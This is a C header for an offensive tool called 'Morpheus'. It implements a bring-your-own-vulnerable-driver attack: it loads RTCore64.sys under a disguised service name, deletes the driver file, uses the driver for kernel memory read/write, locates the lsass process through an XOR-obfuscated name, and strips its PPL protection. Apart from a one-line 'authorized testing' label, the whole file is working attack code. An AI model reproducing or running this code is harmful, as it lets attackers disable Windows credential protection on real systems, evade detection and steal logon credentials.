/*
 * byovd.h — BYOVD module for Morpheus (PPL bypass + ObCallback neutralization)
 *
 * Single-header implementation. #define BYOVD_IMPLEMENTATION in ONE .c file
 * before including to get the function bodies.
 *
 * Supported drivers: RTCore64.sys (default), gdrv.sys (fallback)
 * FOR AUTHORIZED TESTING ONLY
 */

#ifndef BYOVD_H
#define BYOVD_H

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

#pragma comment(lib, "ntdll.lib")

// ===== RTCore64 IOCTL interface =====
#define RTCORE_DEVICE_NAME  L"\\\\.\\RTCore64"
#define RTCORE_IOCTL_READ   0x80002048
#define RTCORE_IOCTL_WRITE  0x8000204C

typedef struct {
    BYTE     Pad0[8];
    DWORD64  Address;
    BYTE     Pad1[8];
    DWORD    Size;
    DWORD    Value;
    BYTE     Pad2[16];
} RTCORE_MEMORY_OP; // 48 bytes

// ===== EPROCESS offsets =====
typedef struct {
    DWORD ActiveProcessLinks;
    DWORD UniqueProcessId;
    DWORD Protection;
    DWORD ImageFileName;
} EPROCESS_OFFSETS;

// ===== Kernel R/W abstraction =====
typedef struct _KERNEL_RW KERNEL_RW;
struct _KERNEL_RW {
    HANDLE hDevice;
    BOOL (*Read)(KERNEL_RW *ctx, DWORD64 addr, void *buf, DWORD size);
    BOOL (*Write)(KERNEL_RW *ctx, DWORD64 addr, void *buf, DWORD size);
};

// ===== BYOVD context =====
typedef struct {
    KERNEL_RW       rw;
    wchar_t         serviceName[64];
    wchar_t         sysFilePath[MAX_PATH];
    DWORD64         ntoskrnlBase;
    DWORD64         lsassEprocess;
    BYTE            originalProtection;
    EPROCESS_OFFSETS offsets;
    BOOL            pplDisabled;
    BOOL            driverLoaded;
} BYOVD_CTX;

// ===== Public API =====
BOOL ByovdInit(BYOVD_CTX *ctx, DWORD lsassPid, const wchar_t *driverPath);
BOOL ByovdDisablePPL(BYOVD_CTX *ctx);
BOOL ByovdRestoreAndCleanup(BYOVD_CTX *ctx);
BOOL IsLsassPPL(DWORD pid);

// ===== Implementation =====
#ifdef BYOVD_IMPLEMENTATION

// --- RTCore64 R/W ---

static BOOL RTCore_Read(KERNEL_RW *ctx, DWORD64 addr, void *buf, DWORD size) {
    // RTCore64 reads 1/2/4 bytes at a time
    BYTE *dst = (BYTE *)buf;
    DWORD off = 0;
    while (off < size) {
        DWORD chunk = size - off;
        if (chunk >= 4) chunk = 4;
        else if (chunk >= 2) chunk = 2;
        else chunk = 1;

        RTCORE_MEMORY_OP op = {0};
        op.Address = addr + off;
        op.Size = chunk;
        DWORD ret = 0;
        if (!DeviceIoControl(ctx->hDevice, RTCORE_IOCTL_READ,
                             &op, sizeof(op), &op, sizeof(op), &ret, NULL))
            return FALSE;
        memcpy(dst + off, &op.Value, chunk);
        off += chunk;
    }
    return TRUE;
}

static BOOL RTCore_Write(KERNEL_RW *ctx, DWORD64 addr, void *buf, DWORD size) {
    BYTE *src = (BYTE *)buf;
    DWORD off = 0;
    while (off < size) {
        DWORD chunk = size - off;
        if (chunk >= 4) chunk = 4;
        else if (chunk >= 2) chunk = 2;
        else chunk = 1;

        RTCORE_MEMORY_OP op = {0};
        op.Address = addr + off;
        op.Size = chunk;
        memcpy(&op.Value, src + off, chunk);
        DWORD ret = 0;
        if (!DeviceIoControl(ctx->hDevice, RTCORE_IOCTL_WRITE,
                             &op, sizeof(op), &op, sizeof(op), &ret, NULL))
            return FALSE;
        off += chunk;
    }
    return TRUE;
}

// --- Windows version ---

static DWORD GetBuildNumber(void) {
    typedef NTSTATUS (NTAPI *pRtlGetVersion)(PRTL_OSVERSIONINFOW);
    pRtlGetVersion fn = (pRtlGetVersion)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetVersion");
    if (!fn) return 0;
    RTL_OSVERSIONINFOW vi = { sizeof(vi) };
    fn(&vi);
    return vi.dwBuildNumber;
}

static BOOL GetEprocessOffsets(DWORD build, EPROCESS_OFFSETS *o) {
    if (build >= 19041) {
        // Win10 2004+ and all Win11
        o->ActiveProcessLinks = 0x448;
        o->UniqueProcessId    = 0x440;
        o->Protection         = 0x87A;
        o->ImageFileName      = 0x5A8;
        return TRUE;
    }
    if (build >= 18362) {
        // Win10 1903/1909
        o->ActiveProcessLinks = 0x2F0;
        o->UniqueProcessId    = 0x2E8;
        o->Protection         = 0x6CA;
        o->ImageFileName      = 0x450;
        return TRUE;
    }
    if (build == 17763) {
        // Server 2019
        o->ActiveProcessLinks = 0x2E8;
        o->UniqueProcessId    = 0x2E0;
        o->Protection         = 0x6CA;
        o->ImageFileName      = 0x450;
        return TRUE;
    }
    return FALSE;
}

// --- PPL check ---

BOOL IsLsassPPL(DWORD pid) {
    // NtQueryInformationProcess with ProcessProtectionInformation (61)
    typedef NTSTATUS (NTAPI *pNtQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    pNtQIP NtQIP = (pNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQueryInformationProcess");
    if (!NtQIP) return FALSE;

    HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!hProc) return TRUE; // assume PPL if we can't even query

    BYTE protection = 0;
    ULONG retLen = 0;
    NTSTATUS st = NtQIP(hProc, 61, &protection, sizeof(protection), &retLen);
    CloseHandle(hProc);

    if (st != 0) return TRUE; // assume PPL on failure
    return (protection != 0);
}

// --- ntoskrnl base ---

static DWORD64 GetNtoskrnlBase(void) {
    typedef NTSTATUS (NTAPI *pNtQSI)(ULONG, PVOID, ULONG, PULONG);
    pNtQSI NtQSI = (pNtQSI)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) return 0;

    ULONG size = 0;
    NtQSI(11, NULL, 0, &size); // SystemModuleInformation = 11
    if (size == 0) return 0;

    BYTE *buf = (BYTE *)malloc(size);
    if (NtQSI(11, buf, size, &size) != 0) { free(buf); return 0; }

    // First module is always ntoskrnl
    // RTL_PROCESS_MODULES: ULONG count at offset 0, first module at offset 8
    DWORD64 base = *(DWORD64 *)(buf + 8 + 0x18); // ImageBase at offset 0x18 in module struct
    free(buf);
    return base;
}

// --- EPROCESS walking ---

static DWORD64 GetSystemEprocess(KERNEL_RW *rw, DWORD64 ntoskrnlBase) {
    HMODULE hNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hNtos) return 0;
    DWORD64 offset = (DWORD64)GetProcAddress(hNtos, "PsInitialSystemProcess") - (DWORD64)hNtos;
    FreeLibrary(hNtos);

    DWORD64 ptrAddr = ntoskrnlBase + offset;
    DWORD64 systemEproc = 0;
    rw->Read(rw, ptrAddr, &systemEproc, 8);
    return systemEproc;
}

static DWORD64 FindLsassEprocess(KERNEL_RW *rw, DWORD64 systemEproc,
                                  DWORD lsassPid, EPROCESS_OFFSETS *o) {
    DWORD64 first = 0;
    rw->Read(rw, systemEproc + o->ActiveProcessLinks, &first, 8);

    DWORD64 entry = first;
    int limit = 4096; // safety
    do {
        DWORD64 eproc = entry - o->ActiveProcessLinks;
        DWORD64 pid = 0;
        rw->Read(rw, eproc + o->UniqueProcessId, &pid, 8);

        if ((DWORD)pid == lsassPid) {
            char name[16] = {0};
            rw->Read(rw, eproc + o->ImageFileName, name, 15);
            char _t[] = {0x36,0x29,0x3b,0x29,0x29,0x74,0x3f,0x22,0x3f,0};
            for(int _i=0;_i<9;_i++) _t[_i]^=0x5A;
            if (_stricmp(name, _t) == 0)
                return eproc;
        }
        rw->Read(rw, entry, &entry, 8); // Flink
    } while (entry != first && --limit > 0);

    return 0;
}

// --- Driver load/unload via registry + NtLoadDriver ---

static void GenServiceName(wchar_t *out, int maxLen) {
    static const wchar_t *names[] = {
        L"WmiApSvc", L"NetBTSvc", L"SysMainSvc",
        L"DevQuerySvc", L"TimeBrokerSvc", L"CoreMsgSvc"
    };
    wcscpy_s(out, maxLen, names[rand() % 6]);
}

static BOOL LoadDriver(const wchar_t *sysPath, const wchar_t *svcName) {
    wchar_t keyPath[512];
    swprintf_s(keyPath, 512, L"SYSTEM\\CurrentControlSet\\Services\\%s", svcName);

    HKEY hKey;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL, 0,
                        KEY_ALL_ACCESS, NULL, &hKey, NULL) != ERROR_SUCCESS)
        return FALSE;

    DWORD type = 1; // SERVICE_KERNEL_DRIVER
    RegSetValueExW(hKey, L"Type", 0, REG_DWORD, (BYTE *)&type, sizeof(DWORD));
    DWORD start = 3; // DEMAND_START
    RegSetValueExW(hKey, L"Start", 0, REG_DWORD, (BYTE *)&start, sizeof(DWORD));

    wchar_t imgPath[512];
    swprintf_s(imgPath, 512, L"\\??\\%s", sysPath);
    RegSetValueExW(hKey, L"ImagePath", 0, REG_EXPAND_SZ,
                   (BYTE *)imgPath, (DWORD)((wcslen(imgPath) + 1) * 2));
    RegCloseKey(hKey);

    // NtLoadDriver
    typedef NTSTATUS (NTAPI *pNtLoadDriver)(PUNICODE_STRING);
    pNtLoadDriver fn = (pNtLoadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtLoadDriver");
    if (!fn) return FALSE;

    wchar_t regPath[512];
    swprintf_s(regPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    UNICODE_STRING uPath;
    uPath.Length = (USHORT)(wcslen(regPath) * 2);
    uPath.MaximumLength = uPath.Length + 2;
    uPath.Buffer = regPath;

    NTSTATUS st = fn(&uPath);
    return (st == 0);
}

static void UnloadDriver(const wchar_t *svcName) {
    typedef NTSTATUS (NTAPI *pNtUnloadDriver)(PUNICODE_STRING);
    pNtUnloadDriver fn = (pNtUnloadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtUnloadDriver");

    wchar_t regPath[512];
    swprintf_s(regPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    UNICODE_STRING uPath;
    uPath.Length = (USHORT)(wcslen(regPath) * 2);
    uPath.MaximumLength = uPath.Length + 2;
    uPath.Buffer = regPath;

    if (fn) fn(&uPath);

    // cleanup registry
    wchar_t keyPath[512];
    swprintf_s(keyPath, 512, L"SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, keyPath);
}

// ===== Public API implementation =====

BOOL ByovdInit(BYOVD_CTX *ctx, DWORD lsassPid, const wchar_t *driverPath) {
    memset(ctx, 0, sizeof(BYOVD_CTX));

    // resolve EPROCESS offsets
    DWORD build = GetBuildNumber();
    if (!GetEprocessOffsets(build, &ctx->offsets)) {
        printf("[!] BYOVD: unsupported build %lu. Risk of BSOD.\n", build);
        return FALSE;
    }
    printf("[*] BYOVD: build %lu, offsets resolved.\n", build);

    // generate service name
    GenServiceName(ctx->serviceName, 64);

    // driver path
    if (driverPath && driverPath[0]) {
        wcscpy_s(ctx->sysFilePath, MAX_PATH, driverPath);
    } else {
        printf("[!] BYOVD: no driver path. Use --driver <path-to-RTCore64.sys>\n");
        return FALSE;
    }

    // load driver
    printf("[*] BYOVD: loading driver as '%ls'...\n", ctx->serviceName);
    if (!LoadDriver(ctx->sysFilePath, ctx->serviceName)) {
        printf("[!] BYOVD: NtLoadDriver failed (0x%08lX). HVCI blocklist?\n", GetLastError());
        return FALSE;
    }
    ctx->driverLoaded = TRUE;

    // delete .sys from disk immediately
    DeleteFileW(ctx->sysFilePath);

    // open device
    ctx->rw.hDevice = CreateFileW(RTCORE_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                                   0, NULL, OPEN_EXISTING, 0, NULL);
    if (ctx->rw.hDevice == INVALID_HANDLE_VALUE) {
        printf("[!] BYOVD: can't open device.\n");
        ByovdRestoreAndCleanup(ctx);
        return FALSE;
    }
    ctx->rw.Read = RTCore_Read;
    ctx->rw.Write = RTCore_Write;

    // find ntoskrnl base
    ctx->ntoskrnlBase = GetNtoskrnlBase();
    if (!ctx->ntoskrnlBase) {
        printf("[!] BYOVD: can't find ntoskrnl base.\n");
        ByovdRestoreAndCleanup(ctx);
        return FALSE;
    }

    // walk EPROCESS list
    DWORD64 sysEproc = GetSystemEprocess(&ctx->rw, ctx->ntoskrnlBase);
    if (!sysEproc) {
        printf("[!] BYOVD: can't read PsInitialSystemProcess.\n");
        ByovdRestoreAndCleanup(ctx);
        return FALSE;
    }

    ctx->lsassEprocess = FindLsassEprocess(&ctx->rw, sysEproc, lsassPid, &ctx->offsets);
    if (!ctx->lsassEprocess) {
        printf("[!] BYOVD: target EPROCESS not found.\n");
        ByovdRestoreAndCleanup(ctx);
        return FALSE;
    }
    printf("[+] BYOVD: target EPROCESS at 0x%llX\n", ctx->lsassEprocess);
    return TRUE;
}

BOOL ByovdDisablePPL(BYOVD_CTX *ctx) {
    DWORD64 protAddr = ctx->lsassEprocess + ctx->offsets.Protection;

    // read current protection
    BYTE prot = 0;
    if (!ctx->rw.Read(&ctx->rw, protAddr, &prot, 1)) {
        printf("[!] BYOVD: can't read Protection field.\n");
        return FALSE;
    }
    ctx->originalProtection = prot;

    if (prot == 0x00) {
        printf("[*] BYOVD: target not protected (0x00), skipping.\n");
        return TRUE;
    }
    if (prot != 0x41) {
        printf("[!] BYOVD: unexpected protection 0x%02X (expected 0x41 PPL-Lsa). Aborting.\n", prot);
        return FALSE;
    }

    // write 0x00 to disable PPL
    BYTE zero = 0x00;
    if (!ctx->rw.Write(&ctx->rw, protAddr, &zero, 1)) {
        printf("[!] BYOVD: write failed.\n");
        return FALSE;
    }

    // verify
    BYTE verify = 0xFF;
    ctx->rw.Read(&ctx->rw, protAddr, &verify, 1);
    if (verify != 0x00) {
        printf("[!] BYOVD: verification failed (read back 0x%02X).\n", verify);
        return FALSE;
    }

    ctx->pplDisabled = TRUE;
    printf("[+] BYOVD: PPL disabled (0x%02X -> 0x00).\n", prot);
    return TRUE;
}

BOOL ByovdRestoreAndCleanup(BYOVD_CTX *ctx) {
    BOOL ok = TRUE;

    // restore PPL
    if (ctx->pplDisabled && ctx->originalProtection != 0) {
        DWORD64 protAddr = ctx->lsassEprocess + ctx->offsets.Protection;
        if (ctx->rw.Write && ctx->rw.Write(&ctx->rw, protAddr, &ctx->originalProtection, 1)) {
            printf("[+] BYOVD: PPL restored (0x%02X).\n", ctx->originalProtection);
        } else {
            printf("[!] BYOVD: PPL restore FAILED. Target remains unprotected.\n");
            ok = FALSE;
        }
        ctx->pplDisabled = FALSE;
    }

    // close device
    if (ctx->rw.hDevice && ctx->rw.hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(ctx->rw.hDevice);
        ctx->rw.hDevice = INVALID_HANDLE_VALUE;
    }

    // unload driver + registry cleanup
    if (ctx->driverLoaded) {
        UnloadDriver(ctx->serviceName);
        ctx->driverLoaded = FALSE;
        printf("[+] BYOVD: driver unloaded, registry cleaned.\n");
    }

    // .sys should already be deleted, but just in case
    DeleteFileW(ctx->sysFilePath);

    return ok;
}

#endif // BYOVD_IMPLEMENTATION
#endif // BYOVD_H
